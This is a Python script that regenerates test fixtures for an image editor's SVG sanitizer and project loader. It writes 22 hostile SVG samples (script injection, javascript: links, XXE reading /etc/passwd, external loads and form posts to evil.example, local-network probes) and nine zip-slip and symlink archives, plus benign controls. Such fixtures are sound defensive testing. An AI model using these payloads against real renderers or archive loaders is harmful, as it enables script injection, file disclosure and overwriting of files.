#!/usr/bin/env python3
"""Regenerates test fixtures for Ming Layer Studio (owner A6). Deterministic; re-run to refresh.

  python3 tests/fixtures/make_fixtures.py

Outputs:
  tests/fixtures/shapes-rgba-256.png      transparent background, 3 shapes (RGBA)
  tests/fixtures/composite-flat-256.png   opaque flattened composite (decompose input)
  tests/fixtures/logo-flat-256.png        flat-colour logo (vectorize input)
  tests/fixtures/malicious-svg/*.svg      hostile SVG corpus; `benign-*.svg` must SURVIVE sanitizing
  tests/fixtures/malicious-project/*.mlsproj  zip-slip / symlink archives for loadProject()
"""
from __future__ import annotations

import io
import os
import stat
import zipfile
from pathlib import Path

from PIL import Image, ImageDraw

HERE = Path(__file__).resolve().parent
SIZE = 256


def shapes_rgba() -> Image.Image:
    im = Image.new("RGBA", (SIZE, SIZE), (0, 0, 0, 0))
    d = ImageDraw.Draw(im)
    d.ellipse((24, 24, 128, 128), fill=(220, 40, 40, 255))
    d.rectangle((128, 96, 232, 200), fill=(40, 120, 220, 200))  # semi-transparent
    d.polygon([(64, 232), (16, 150), (112, 150)], fill=(40, 180, 90, 255))
    return im


def composite_flat() -> Image.Image:
    im = Image.new("RGB", (SIZE, SIZE), (246, 242, 232))
    d = ImageDraw.Draw(im)
    d.rectangle((0, 180, SIZE, SIZE), fill=(90, 160, 90))
    d.ellipse((160, 20, 232, 92), fill=(250, 200, 40))
    d.rounded_rectangle((60, 60, 196, 160), radius=18, fill=(60, 80, 160))
    d.text((80, 100), "MING", fill=(255, 255, 255))
    return im


def logo_flat() -> Image.Image:
    im = Image.new("RGB", (SIZE, SIZE), (255, 255, 255))
    d = ImageDraw.Draw(im)
    d.polygon([(128, 20), (236, 220), (20, 220)], fill=(17, 24, 39))
    d.ellipse((96, 110, 160, 174), fill=(245, 158, 11))
    return im


# ------------------------------------------------------------------ malicious SVG corpus
# Each entry: filename -> markup. Every one of these must be neutralised by sanitizeSvgMarkup().
# Keep payloads inert (alert/evil.example) — they are test data, never executed by the suite.
MALICIOUS_SVG: dict[str, str] = {
    "01-script-tag.svg": '<svg xmlns="http://www.w3.org/2000/svg" width="10" height="10"><script>alert(1)</script><path d="M0 0h10v10H0z"/></svg>',
    "02-onload-root.svg": '<svg xmlns="http://www.w3.org/2000/svg" onload="alert(2)" width="10" height="10"><path d="M0 0h10v10H0z"/></svg>',
    "03-onclick-path.svg": '<svg xmlns="http://www.w3.org/2000/svg" width="10" height="10"><path onclick="alert(3)" onmouseover="alert(4)" d="M0 0h10v10H0z"/></svg>',
    "04-foreignobject-html.svg": '<svg xmlns="http://www.w3.org/2000/svg" width="40" height="40"><foreignObject width="40" height="40"><body xmlns="http://www.w3.org/1999/xhtml"><img src="x" onerror="alert(5)"/><iframe src="http://evil.example/f"></iframe></body></foreignObject></svg>',
    "05-javascript-href.svg": '<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" width="10" height="10"><a href="javascript:alert(6)"><path d="M0 0h10v10H0z"/></a><a xlink:href="javascript:alert(7)"><rect width="5" height="5"/></a></svg>',
    "06-xlink-http-image.svg": '<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" width="10" height="10"><image xlink:href="http://evil.example/track.png" width="10" height="10"/></svg>',
    "07-use-external.svg": '<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" width="10" height="10"><use href="http://evil.example/sprite.svg#a"/><use xlink:href="https://evil.example/sprite.svg#b"/></svg>',
    "08-style-import-url.svg": '<svg xmlns="http://www.w3.org/2000/svg" width="10" height="10"><style>@import url(http://evil.example/x.css); path { fill: url(http://evil.example/p.svg#f); background: url("http://evil.example/bg.png"); }</style><path d="M0 0h10v10H0z"/></svg>',
    "09-doctype-entity-expansion.svg": '<?xml version="1.0"?>\n<!DOCTYPE svg [\n<!ENTITY a "aaaaaaaaaa">\n<!ENTITY b "&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;">\n<!ENTITY c "&b;&b;&b;&b;&b;&b;&b;&b;&b;&b;">\n<!ENTITY xxe SYSTEM "file:///etc/passwd">\n<!ENTITY ext SYSTEM "http://evil.example/ext.dtd">\n]>\n<svg xmlns="http://www.w3.org/2000/svg" width="10" height="10"><text>&c;&xxe;</text><path d="M0 0h10v10H0z"/></svg>',
    "10-data-html-href.svg": '<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" width="10" height="10"><a href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxMCk8L3NjcmlwdD4="><rect width="5" height="5"/></a><use xlink:href="data:image/svg+xml;base64,PHN2Zy8+#x"/><image href="data:text/html,&lt;script&gt;alert(11)&lt;/script&gt;" width="5" height="5"/></svg>',
    "11-css-expression-behavior.svg": '<svg xmlns="http://www.w3.org/2000/svg" width="10" height="10"><style>path { width: expression(alert(12)); behavior: url(http://evil.example/x.htc); -moz-binding: url(http://evil.example/x.xml#b); }</style><path style="width:expression(alert(13))" d="M0 0h10v10H0z"/></svg>',
    "12-lan-probe-image.svg": '<svg xmlns="http://www.w3.org/2000/svg" width="10" height="10"><image href="http://127.0.0.1:8091/v1/models" width="10" height="10"/><image href="http://192.168.1.1/admin.png" width="10" height="10"/></svg>',
    "13-animate-href-js.svg": '<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" width="10" height="10"><a><rect width="10" height="10"><animate attributeName="href" values="javascript:alert(14)" dur="1s" repeatCount="indefinite"/></rect></a><set attributeName="onmouseover" to="alert(15)"/><animate xlink:href="#r" attributeName="xlink:href" to="javascript:alert(16)"/></svg>',
    "14-iframe-embed-object.svg": '<svg xmlns="http://www.w3.org/2000/svg" width="10" height="10"><iframe src="http://evil.example/"/><embed src="http://evil.example/x.swf"/><object data="http://evil.example/o.html"/></svg>',
    "15-base-href.svg": '<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" width="10" height="10"><base href="http://evil.example/"/><use xlink:href="sprite.svg#s"/><path d="M0 0h10v10H0z"/></svg>',
    "16-entity-encoded-scheme.svg": '<svg xmlns="http://www.w3.org/2000/svg" width="10" height="10"><a href="&#x6A;&#x61;&#x76;&#x61;&#x73;&#x63;&#x72;&#x69;&#x70;&#x74;&#x3A;alert(17)"><rect width="5" height="5"/></a><a href="&#106;avascript:alert(18)"><rect width="5" height="5"/></a></svg>',
    "17-case-and-whitespace.svg": '<svg xmlns="http://www.w3.org/2000/svg" width="10" height="10"><SCRIPT>alert(19)</SCRIPT><path ONLOAD="alert(20)" d="M0 0h10v10H0z"/><a href="  JaVa\tScRiPt:alert(21)"><rect width="5" height="5"/></a><a href="java&#x09;script:alert(22)"><rect width="5" height="5"/></a></svg>',
    "18-namespace-prefix-script.svg": '<svg:svg xmlns:svg="http://www.w3.org/2000/svg" width="10" height="10"><svg:script>alert(23)</svg:script><svg:path d="M0 0h10v10H0z"/></svg:svg>',
    "19-feimage-filter-external.svg": '<svg xmlns="http://www.w3.org/2000/svg" width="10" height="10"><defs><filter id="f"><feImage href="http://evil.example/fi.png"/></filter></defs><rect width="10" height="10" filter="url(#f)"/></svg>',
    "20-cursor-and-fill-external.svg": '<svg xmlns="http://www.w3.org/2000/svg" width="10" height="10"><path style="cursor:url(http://evil.example/c.cur),auto" fill="url(http://evil.example/p.svg#p)" d="M0 0h10v10H0z"/></svg>',
    "21-cdata-script.svg": '<svg xmlns="http://www.w3.org/2000/svg" width="10" height="10"><style><![CDATA[ @import "http://evil.example/cdata.css"; ]]></style><script><![CDATA[alert(24)]]></script><path d="M0 0h10v10H0z"/></svg>',
    "22-meta-refresh-html-embed.svg": '<svg xmlns="http://www.w3.org/2000/svg" width="10" height="10"><foreignObject><html xmlns="http://www.w3.org/1999/xhtml"><meta http-equiv="refresh" content="0;url=http://evil.example/"/><form action="http://evil.example/post"><input name="k"/></form></html></foreignObject><path d="M0 0h10v10H0z"/></svg>',
}

# Benign controls: a sanitizer that deletes these has over-blocked. Internal refs (#id) must survive.
BENIGN_SVG: dict[str, str] = {
    "benign-01-paths.svg": '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 256 256" width="256" height="256"><path d="M10 10 L246 10 L128 240 Z" fill="#1f2937"/><rect x="20" y="20" width="60" height="40" fill="#f59e0b" opacity="0.8"/><polygon points="150,150 200,150 175,200" fill="#10b981"/></svg>',
    "benign-02-internal-gradient.svg": '<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" viewBox="0 0 256 256" width="256" height="256"><defs><linearGradient id="g1" x1="0" y1="0" x2="1" y2="1"><stop offset="0" stop-color="#ff0000"/><stop offset="1" stop-color="#0000ff"/></linearGradient><clipPath id="c1"><circle cx="128" cy="128" r="100"/></clipPath></defs><rect width="256" height="256" fill="url(#g1)" clip-path="url(#c1)"/><use href="#c1"/></svg>',
}

# ------------------------------------------------------------------ zip-slip project archives (.mlsproj)
def zip_bytes(entries: list[tuple[str, bytes]], symlinks: list[tuple[str, str]] | None = None) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_DEFLATED) as z:
        for name, data in entries:
            z.writestr(name, data)
        for name, target in symlinks or []:
            info = zipfile.ZipInfo(name)
            info.create_system = 3  # unix
            info.external_attr = (stat.S_IFLNK | 0o777) << 16
            z.writestr(info, target)
    return buf.getvalue()


# Real .mlsproj format (src/persistence/project.ts saveProject/loadProject): root `project.json`,
# format 'mls-project', version 1. Entries outside project.json / rasters/* / vectors/* are rejected by the loader.
PROJECT = (
    b'{"format":"mls-project","version":1,"app":"Ming Layer Studio","savedAt":"2026-01-01T00:00:00.000Z",'
    b'"doc":{"id":"x","name":"x","width":8,"height":8,"layers":[],"meta":{"createdAt":"2026-01-01T00:00:00Z"}}}'
)
MALICIOUS_PROJECTS: dict[str, bytes] = {
    # Each hostile archive also contains a valid project.json, so the ONLY reason to reject is the hostile entry.
    "01-parent-traversal.mlsproj": zip_bytes([("project.json", PROJECT), ("../../evil.txt", b"pwned")]),
    "02-absolute-path.mlsproj": zip_bytes([("project.json", PROJECT), ("/tmp/evil.txt", b"pwned")]),
    "03-windows-drive.mlsproj": zip_bytes([("project.json", PROJECT), ("C:/Windows/evil.txt", b"pwned")]),
    "04-backslash-traversal.mlsproj": zip_bytes([("project.json", PROJECT), ("rasters\\..\\..\\evil.txt", b"pwned")]),
    "05-symlink-to-etc.mlsproj": zip_bytes([("project.json", PROJECT)], symlinks=[("rasters/layer-0000.png", "/etc/passwd")]),
    "06-nested-traversal-in-layer.mlsproj": zip_bytes([("project.json", PROJECT), ("rasters/a/../../../../evil.png", b"\x89PNG")]),
    "07-null-byte-name.mlsproj": zip_bytes([("project.json", PROJECT), ("rasters/ok\x00../../evil.png", b"x")]),
    "08-manifest-not-json.mlsproj": zip_bytes([("project.json", b"<html>not json</html>")]),
    "09-missing-manifest.mlsproj": zip_bytes([("rasters/layer-0000.png", b"\x89PNG")]),
}

# Benign project: must load (control for false positives in the zip-slip checks).
BENIGN_PROJECTS: dict[str, bytes] = {
    "benign-01-minimal.mlsproj": zip_bytes([("project.json", PROJECT)]),
}


def main() -> None:
    (HERE / "shapes-rgba-256.png").write_bytes(_png(shapes_rgba()))
    (HERE / "composite-flat-256.png").write_bytes(_png(composite_flat()))
    (HERE / "logo-flat-256.png").write_bytes(_png(logo_flat()))

    svg_dir = HERE / "malicious-svg"
    svg_dir.mkdir(exist_ok=True)
    for name, body in {**MALICIOUS_SVG, **BENIGN_SVG}.items():
        (svg_dir / name).write_text(body, encoding="utf-8")

    proj_dir = HERE / "malicious-project"
    proj_dir.mkdir(exist_ok=True)
    for name, data in {**MALICIOUS_PROJECTS, **BENIGN_PROJECTS}.items():
        (proj_dir / name).write_bytes(data)

    print(f"wrote {len(MALICIOUS_SVG)} malicious svg, {len(BENIGN_SVG)} benign svg, "
          f"{len(MALICIOUS_PROJECTS)} hostile + {len(BENIGN_PROJECTS)} benign projects")


def _png(im: Image.Image) -> bytes:
    buf = io.BytesIO()
    im.save(buf, format="PNG", optimize=True)
    return buf.getvalue()


if __name__ == "__main__":
    os.chdir(HERE)
    main()
